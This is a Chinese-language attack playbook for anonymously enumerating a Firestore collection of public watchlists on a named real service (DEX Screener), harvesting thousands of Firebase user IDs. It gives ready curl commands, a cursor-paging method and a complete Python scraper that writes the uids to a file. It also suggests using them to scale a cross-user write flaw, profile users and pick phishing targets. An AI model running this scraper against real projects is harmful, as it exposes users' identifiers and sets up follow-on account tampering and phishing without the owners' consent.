# Firestore 匿名 runQuery：按 visibility=="public" 全量枚举 watchlists → 批量外带 Firebase uid

## 0. 适用面

任何 Firebase / Firestore 原生的前端产品，只要同时满足：

1. 「公开分享」类功能把数据放在**共享集合**里，靠文档字段 `visibility`（或 `isPublic`/`public`）区分；
2. 安全规则写成「只放行带等值过滤的 list 查询」，典型形态：

```
match /watchlists/{docId} {
  allow get:    if false;
  allow list:   if res.data.visibility == "public";   // 匿名也可命中
  allow create: if request.auth != null && res.data.userId == request.auth.uid;
  allow update: if request.auth != null && res.data.userId == request.auth.uid;
}
```

则匿名调用 `POST .../documents:runQuery`（带 `where visibility=="public"`）会正常 200，
再配合 `orderBy __name__` + `startAt(referenceValue)` 游标即可把**全量公开文档**搬走。
本例：DEX Screener，project `dex-screener-16543`，集合 `watchlists`。

> 注意：这不是「规则全开」。去掉 where 的查询和集合 list 都是 403 —— 规则确实只放行了
> `visibility=="public"` 这一种查询形态。缺陷点在于**业务上把全站公开自选当成可匿名批量拉取的数据源**，
> 而每条文档带稳定的 `userId`，等于把全站用户身份标识做成了可枚举字典。

## 1. 前置条件

- 无需认证：不带 `Authorization`、不带 Cookie。Firebase ID token 完全不需要。
- 能从目标前端 bundle 里取到 `projectId` 与集合名（grep `projectId`、`firestore`、`collection(`）。
- 必须直连 `firestore.googleapis.com`：
  - shell：`curl --noproxy '*'`
  - python：`urllib.request.build_opener(urllib.request.ProxyHandler({}))` 或 `requests(trust_env=False)`
  - 走系统代理/透明代理会拿到代理页伪造的 200 或改写后的 body，是本类目标最常见的误判来源。
- 只读操作，不需要清理动作。

## 2. 一发定性（curl）

```bash
PID=<projectId>; COL=watchlists
curl -sS --noproxy '*' -X POST \
  "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents:runQuery" \
  -H 'Content-Type: application/json' \
  -d '{"structuredQuery":{
        "from":[{"collectionId":"'"$COL"'"}],
        "where":{"fieldFilter":{
            "field":{"fieldPath":"visibility"},
            "op":"EQUAL",
            "value":{"stringValue":"public"}}},
        "limit":300,
        "orderBy":[{"field":{"fieldPath":"__name__"},"direction":"ASCENDING"}]}}'
```

命中回显形如：

```json
[{"document":{"name":"projects/<PID>/databases/(default)/documents/watchlists/004L7r140zmUAoIPXW2r",
  "fields":{"userId":{"stringValue":"zhL4…"},"name":{"stringValue":"Guud"},
            "pairs":{"arrayValue":{"values":[ … ]}}}}}]
```

判据：**200 + 数组内有 `document.fields.userId`**。空数组 `[{"readTime":…}]` = 规则通了但当前无数据，
不是漏洞成立；403 = 规则没放行这条查询。

## 3. 游标分页：拿全量

`startAt` 的值用上一页最后一个文档的 `name`（完整路径）原样填入，`before:false` 表示含端点：

```json
"startAt":{"values":[{"referenceValue":"projects/<PID>/databases/(default)/documents/watchlists/<上页末ID>"}],
           "before":false}
```

- 必须 `orderBy __name__ ASCENDING` 才能用 `referenceValue` 游标；换别的字段排序时 `startAt` 要用
  `{"values":[{"stringValue":...}],"before":false}` 且排序键必须唯一，否则会漏/重。
- `startAt` 含端点，每页首条会与上一页末尾重复 —— 按 `document.name` 去重。
- 终止条件：本页返回条数 < limit。
- 别用大 `offset`：Firestore 对 offset 有上限且成本线性；游标是正解。

脚本（本条目落盘文件）：

```bash
python3 firestore_public_watchlist_enum.py <PID> [COL] [PAGE]
# 例：python3 firestore_public_watchlist_enum.py dex-screener-16543 watchlists 300
```

输出：总文档数、唯一 userId 数、按条数排序的样本 JSON，便于直接接后续利用。

## 4. 阴性对照（区分「规则全开」与「只放行该查询」）

| 对照 | 期望 | 含义 |
|---|---|---|
| 同一 runQuery 去掉 `where` | 403 Missing or insufficient permissions | 规则没放行「拉全集合」 |
| `GET /v1/projects/<PID>/databases/(default)/documents/<COL>?pageSize=1` | 403 | 没给集合 list 权限 |
| 匿名 `GET .../documents/<COL>/<某条 private 文档>` | 403 | 单文档 get 关闭，不是任意读 |

三条全 403 才说明「部分开放」。若其中任何一条 200，问题比本条更重，按对应档位重写。

## 5. 失败常见原因

- **走代理**：假 200 / 空数组 / HTML 页。先 `curl --noproxy '*' -v` 看真实状态码与 content-type。
- **400 API key**：Firestore REST 在部分项目需要 `?key=<前端 firebaseConfig.apiKey>`（公开值）。从 bundle 取，
  这不是凭据泄露，只是调用参数。
- **403 且提示 App Check**：项目启用 App Check，需 `X-Firebase-AppCheck`，一般无法匿名绕过，收手。
- **字段/集合名不对**：`visibility` 可能叫 `isPublic` / `public`；集合可能是 `watchlists` / `alerts` /
  `notificationSettings`。从 bundle 里 grep 实际名字，别猜。
- **orderBy 与 where 组合报错**：Firestore 对复合查询要求索引，缺索引会返回带
  `create_composite_index` 链接的 400；此时只保留 `__name__` 排序（不需要复合索引）。

## 6. 影响边界（如实）

- 可：匿名批量读取所有 `visibility=="public"` 的文档 → 全站用户 Firebase uid + 自选名 + 币对列表。
  本例 20 页 ×300 条 = 6000 条 / 5673 个唯一 uid，耗时约 40.7s，且未穷尽（文档 ID 只翻到 `5…` 前缀）。
- 可（次生）：uid 是「规则缺 userId 不可变 → PATCH updateMask 跨用户写入」类缺陷的**规模化定位输入**；
  也可用于用户自选偏好画像、给钓鱼条目选目标。
- 不可：读 private 文档、按 uid 反查任意用户文档、写入/删除。
- 不构成账号接管：只有 uid/自选名/币对，无邮箱、手机号、token。
- 定级 medium 的依据：数据本身敏感度低，但提供了稳定的用户标识枚举面，并放大了同项目其他写入类缺陷的影响半径。

## 7. 脚本正文

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""匿名枚举 Firestore 中 visibility=="public" 的共享集合，游标分页取全量，统计唯一 userId。

用法: python3 firestore_public_watchlist_enum.py <projectId> [collection] [pageSize] [maxPages]
只读；不需要任何凭据；必须直连（脚本内已禁用代理）。
"""
import json
import sys
import time
import urllib.request

PID = sys.argv[1] if len(sys.argv) > 1 else "REPLACE_ME"
COL = sys.argv[2] if len(sys.argv) > 2 else "watchlists"
PAGE = int(sys.argv[3]) if len(sys.argv) > 3 else 300
MAX_PAGES = int(sys.argv[4]) if len(sys.argv) > 4 else 200

EP = ("https://firestore.googleapis.com/v1/projects/%s/databases/(default)/documents:runQuery" % PID)
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 禁止走代理


def post(body):
    req = urllib.request.Request(
        EP,
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with OPENER.open(req, timeout=30) as r:
        return r.status, json.loads(r.read().decode())


def build(last_name=None, with_where=True):
    sq = {
        "from": [{"collectionId": COL}],
        "limit": PAGE,
        "orderBy": [{"field": {"fieldPath": "__name__"}, "direction": "ASCENDING"}],
    }
    if with_where:
        sq["where"] = {"fieldFilter": {
            "field": {"fieldPath": "visibility"},
            "op": "EQUAL",
            "value": {"stringValue": "public"},
        }}
    if last_name:
        sq["startAt"] = {"values": [{"referenceValue": last_name}], "before": False}
    return {"structuredQuery": sq}


def docs_of(payload):
    out = []
    for item in payload:
        d = item.get("document")
        if d:
            out.append(d)
    return out


def main():
    # 0) 阴性对照：去掉 where 应当 403
    try:
        st, body = post(build(None, with_where=False))
        print("[!] 无 where 查询返回 %s —— 规则可能全开，先按更严重档位评估" % st)
    except urllib.error.HTTPError as e:
        print("[+] 阴性对照 无 where -> HTTP %s（预期 403）" % e.code)
    except Exception as e:
        print("[!] 阴性对照异常（先查代理/网络）: %r" % (e,))

    seen = set()
    uids = set()
    last = None
    pages = 0
    t0 = time.time()
    while pages < MAX_PAGES:
        st, payload = post(build(last))
        docs = docs_of(payload)
        new = [d for d in docs if d["name"] not in seen]
        for d in new:
            seen.add(d["name"])
            uid = d.get("fields", {}).get("userId", {}).get("stringValue")
            if uid:
                uids.add(uid)
        pages += 1
        print("[%02d] HTTP %s  got=%d  new=%d  total=%d  uids=%d"
              % (pages, st, len(docs), len(new), len(seen), len(uids)))
        if len(docs) < PAGE:
            break
        last = docs[-1]["name"]
        time.sleep(0.3)          # 温和节流，避免触发配额
    print("[=] 完成 %d 页 / %d 文档 / %d 唯一 userId / %.1fs"
          % (pages, len(seen), len(uids), time.time() - t0))
    with open("public_watchlist_uids.txt", "w") as f:
        f.write("\n".join(sorted(uids)))
    print("[=] uid 列表 -> public_watchlist_uids.txt")


if __name__ == "__main__":
    main()
```